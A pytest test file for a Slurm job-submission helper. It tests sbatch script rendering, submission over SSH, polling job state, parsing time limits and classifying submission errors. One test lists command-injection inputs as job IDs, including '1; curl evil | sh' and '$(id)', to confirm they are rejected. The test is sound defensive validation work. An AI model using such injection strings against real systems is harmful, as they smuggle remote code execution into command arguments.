# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: OpenMDW-1.1

from __future__ import annotations

import subprocess
from collections.abc import Sequence
from pathlib import Path

import pytest

from cosmos_framework.tools.tokenizer.radar.cluster_score import slurm

pytestmark = [pytest.mark.L0, pytest.mark.CPU]

SETTINGS = slurm.SlurmSettings(
    partition="cpu",
    account="acct",
    repo_root="/shared/cosmos-framework",
    gpu_partition="gpu",
    qos="short",
    container_image="/img/i4.sqsh",
    container_mounts="/shared:/shared",
    extra_sbatch=("--wckey=p1",),
    ssh_host="login",
)


def test_cpu_job_script_carries_the_settings_and_no_placeholder(tmp_path: Path) -> None:
    job = slurm.JobSpec("score_a_counts", "counts", ("unit", "--unit", "a", "--phase", "counts"))
    text = slurm.render_sbatch(job, SETTINGS, tmp_path / "logs")
    assert "@@" not in text
    for expected in (
        "#SBATCH --job-name=score_a_counts",
        "#SBATCH --partition=cpu",
        "#SBATCH --account=acct",
        "#SBATCH --qos=short",
        "#SBATCH --wckey=p1",
        f"#SBATCH --output={tmp_path / 'logs' / 'score_a_counts-%j.out'}",
        "--container-image=/img/i4.sqsh",
        "--container-mounts=/shared:/shared",
        "-m cosmos_framework.tools.tokenizer.radar.cluster_score unit --unit a --phase counts",
        "cd /shared/cosmos-framework",
    ):
        assert expected in text
    assert "--gres" not in text


def test_gpu_job_uses_the_gpu_partition_and_no_cpu_qos(tmp_path: Path) -> None:
    job = slurm.JobSpec("d", "decode", ("unit",), gpu=True)
    text = slurm.render_sbatch(job, SETTINGS, tmp_path)
    assert "#SBATCH --partition=gpu" in text and "#SBATCH --gres=gpu:4" in text and "--qos" not in text
    with pytest.raises(ValueError, match="GPU partition"):
        slurm.render_sbatch(job, slurm.SlurmSettings(partition="cpu", account="a", repo_root="/r"), tmp_path)


def test_without_a_container_the_command_runs_directly(tmp_path: Path) -> None:
    plain = slurm.SlurmSettings(partition="cpu", account="a", repo_root="/r dir")
    text = slurm.render_sbatch(slurm.JobSpec("j", "headline", ("headline", "--manifest", "m j.json")), plain, tmp_path)
    assert "srun" not in text and "cd '/r dir'" in text and "'m j.json'" in text


class FakeRunner:
    def __init__(self, replies: Sequence[tuple[int, str]]):
        self.replies = list(replies)
        self.calls: list[tuple[list[str], str | None]] = []

    def __call__(self, argv: Sequence[str], stdin: str | None) -> subprocess.CompletedProcess[str]:
        self.calls.append((list(argv), stdin))
        rc, out = self.replies.pop(0)
        return subprocess.CompletedProcess(list(argv), rc, out, "")


def test_submit_goes_through_ssh_with_dependencies_and_the_node_cap(tmp_path: Path) -> None:
    settings = slurm.SlurmSettings(
        partition="p", account="a", repo_root="/r", ssh_host="login", node_cap_command="cap --nodes 1"
    )
    runner = FakeRunner([(0, ""), (0, "4242;cluster\n")])
    job = slurm.JobSpec("j", "counts", (), after=("11", "12"))
    assert slurm.Scheduler(settings, runner).submit(job, tmp_path / "j.sbatch") == "4242"
    (cap_argv, cap_in), (sb_argv, sb_in) = runner.calls
    assert cap_argv == ["ssh", "-o", "BatchMode=yes", "login", "bash", "-s"] and cap_in == "cap --nodes 1\n"
    assert sb_argv[:2] == ["ssh", "-o"] and sb_in is not None
    assert sb_in.startswith("sbatch --parsable --dependency=afterok:11:12 --kill-on-invalid-dep=yes ")


def test_a_refused_node_cap_or_failed_sbatch_raises(tmp_path: Path) -> None:
    settings = slurm.SlurmSettings(partition="p", account="a", repo_root="/r", node_cap_command="cap")
    job = slurm.JobSpec("j", "counts", ())
    with pytest.raises(RuntimeError, match="node cap refused"):
        slurm.Scheduler(settings, FakeRunner([(1, "full")])).submit(job, tmp_path / "j")
    plain = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    with pytest.raises(RuntimeError, match="sbatch failed"):
        slurm.Scheduler(plain, FakeRunner([(1, "bad partition")])).submit(job, tmp_path / "j")


def test_wait_polls_until_every_job_is_terminal() -> None:
    settings = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    runner = FakeRunner(
        [(0, "1|RUNNING\n2|PENDING\n"), (0, "1|COMPLETED\n2|RUNNING\n"), (0, "1|COMPLETED\n2|CANCELLED by 0\n")]
    )
    sleeps: list[float] = []
    states = slurm.Scheduler(settings, runner, sleeps.append).wait(["1", "2"], poll_seconds=5)
    assert states == {"1": "COMPLETED", "2": "CANCELLED"} and sleeps == [5, 5]


def test_wait_retries_a_failing_sacct_and_then_reports_it() -> None:
    settings = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    sleeps: list[float] = []
    ok = FakeRunner([(1, ""), (0, "1|COMPLETED\n")])
    assert slurm.Scheduler(settings, ok, sleeps.append).wait(["1"], poll_seconds=2) == {"1": "COMPLETED"}
    assert sleeps == [2]
    broken = FakeRunner([(1, "")] * 5)
    with pytest.raises(RuntimeError, match="sacct failed"):
        slurm.Scheduler(settings, broken, lambda _s: None).wait(["1"])


def test_a_hung_command_is_cut_off_and_reported(monkeypatch: pytest.MonkeyPatch) -> None:
    def hang(*_a: object, **_k: object) -> subprocess.CompletedProcess[str]:
        raise subprocess.TimeoutExpired("ssh", 600)

    monkeypatch.setattr(subprocess, "run", hang)
    result = slurm.default_runner(["ssh", "login"], "sacct")
    assert result.returncode == 124 and "timed out" in result.stderr


@pytest.mark.parametrize(
    ("text", "seconds"),
    [("30", 1800), ("10:30", 630), ("04:00:00", 14400), ("1-02", 93600), ("1-02:30", 95400), ("1-02:30:15", 95415)],
)
def test_time_limit_seconds_reads_every_slurm_form(text: str, seconds: int) -> None:
    assert slurm.time_limit_seconds(text) == seconds


@pytest.mark.parametrize("text", ["", "soon", "1:2:3:4", "x-1", "1-"])
def test_time_limit_seconds_refuses_anything_else(text: str) -> None:
    with pytest.raises(ValueError, match="time limit"):
        slurm.time_limit_seconds(text)


def test_cancel_names_exactly_the_given_job_ids() -> None:
    settings = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    runner = FakeRunner([(0, "")])
    slurm.Scheduler(settings, runner).cancel(["11", "12"])
    assert runner.calls[0][1] == "scancel 11 12\n"
    slurm.Scheduler(settings, runner).cancel([])
    assert len(runner.calls) == 1


@pytest.mark.parametrize("bad", ["1; curl evil | sh", "", "12 13", "$(id)", "1,2", 7, None])
def test_states_refuses_anything_but_digit_job_ids(bad: object) -> None:
    settings = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    runner = FakeRunner([(0, "")])
    with pytest.raises(ValueError, match="not a Slurm job id"):
        slurm.Scheduler(settings, runner).states(["5", bad])  # type: ignore[list-item]
    assert runner.calls == []


def test_states_asks_sacct_for_exactly_the_given_ids() -> None:
    settings = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    runner = FakeRunner([(0, "11|COMPLETED\n12|RUNNING\n")])
    assert slurm.Scheduler(settings, runner).states(["11", "12"]) == {"11": "COMPLETED", "12": "RUNNING"}
    assert runner.calls[0][1] == "sacct -X -n -P -j 11,12 -o JobID,State\n"


def test_only_a_clear_refusal_is_reported_as_refused_and_anything_else_as_uncertain(tmp_path: Path) -> None:
    """Slurm may have accepted the job when the reply was lost (ssh dropped, timeout, garbled output)."""
    job = slurm.JobSpec("j", "counts", ())
    plain = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    capped = slurm.SlurmSettings(partition="p", account="a", repo_root="/r", node_cap_command="cap")
    with pytest.raises(slurm.SubmitRefused):
        slurm.Scheduler(plain, FakeRunner([(1, "sbatch: error: invalid partition")])).submit(job, tmp_path / "j")
    with pytest.raises(slurm.SubmitRefused):
        slurm.Scheduler(capped, FakeRunner([(1, "full")])).submit(job, tmp_path / "j")
    for reply in [(124, "timed out after 600 s"), (255, "ssh: connection reset"), (0, "no job id here")]:
        with pytest.raises(RuntimeError, match="sbatch failed") as caught:
            slurm.Scheduler(plain, FakeRunner([reply])).submit(job, tmp_path / "j")
        assert not isinstance(caught.value, slurm.SubmitRefused)


@pytest.mark.parametrize("code", [-15, -9, 143, 137, 130])
def test_a_sbatch_killed_by_a_signal_is_uncertain_not_refused(tmp_path: Path, code: int) -> None:
    """-15 (Python) and 128+n (Bash) mean the submit process was terminated, possibly after Slurm took the job."""
    job = slurm.JobSpec("j", "counts", ())
    plain = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    with pytest.raises(RuntimeError, match="sbatch failed") as caught:
        slurm.Scheduler(plain, FakeRunner([(code, "sbatch: error: Terminated")])).submit(job, tmp_path / "j")
    assert not isinstance(caught.value, slurm.SubmitRefused)


def test_a_non_zero_exit_without_a_message_is_uncertain_not_refused(tmp_path: Path) -> None:
    job = slurm.JobSpec("j", "counts", ())
    plain = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    with pytest.raises(RuntimeError, match="sbatch failed") as caught:
        slurm.Scheduler(plain, FakeRunner([(1, "")])).submit(job, tmp_path / "j")
    assert not isinstance(caught.value, slurm.SubmitRefused)


@pytest.mark.parametrize(
    "message",
    [
        "sbatch: error: Batch job submission failed: Socket timed out on send/recv operation",
        "sbatch: error: Batch job submission failed: Unable to contact slurm controller (connect failure)",
        "sbatch: error: Batch job submission failed: Zero Bytes were transmitted or received",
        "sbatch: error: slurm_persist_conn_open_without_init: failed to open persistent connection",
        "sbatch: error: Batch job submission failed: Connection timed out",
        "sbatch: error: something nobody has seen before",
    ],
)
def test_an_sbatch_error_that_may_be_a_lost_reply_is_uncertain_not_refused(tmp_path: Path, message: str) -> None:
    """sbatch exits 1 for a controller timeout too, and the controller may have queued the job before it went quiet."""
    job = slurm.JobSpec("j", "counts", ())
    plain = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    with pytest.raises(RuntimeError, match="sbatch failed") as caught:
        slurm.Scheduler(plain, FakeRunner([(1, message)])).submit(job, tmp_path / "j")
    assert not isinstance(caught.value, slurm.SubmitRefused)


@pytest.mark.parametrize(
    "message",
    [
        "sbatch: error: invalid partition specified: gpu",
        "sbatch: error: Batch job submission failed: Invalid account or account/partition combination specified",
        "sbatch: error: Batch job submission failed: Invalid qos specification",
        "sbatch: error: AssocMaxSubmitJobLimit",
        "sbatch: error: Batch job submission failed: Job violates accounting/QOS policy (job submit limit, user's size and/or time limits)",
        "sbatch: error: Batch job submission failed: Requested node configuration is not available",
        "sbatch: error: Unable to open file /x/job.sbatch",
    ],
)
def test_an_sbatch_error_that_names_a_rejection_is_still_refused(tmp_path: Path, message: str) -> None:
    job = slurm.JobSpec("j", "counts", ())
    plain = slurm.SlurmSettings(partition="p", account="a", repo_root="/r")
    with pytest.raises(slurm.SubmitRefused):
        slurm.Scheduler(plain, FakeRunner([(1, message)])).submit(job, tmp_path / "j")
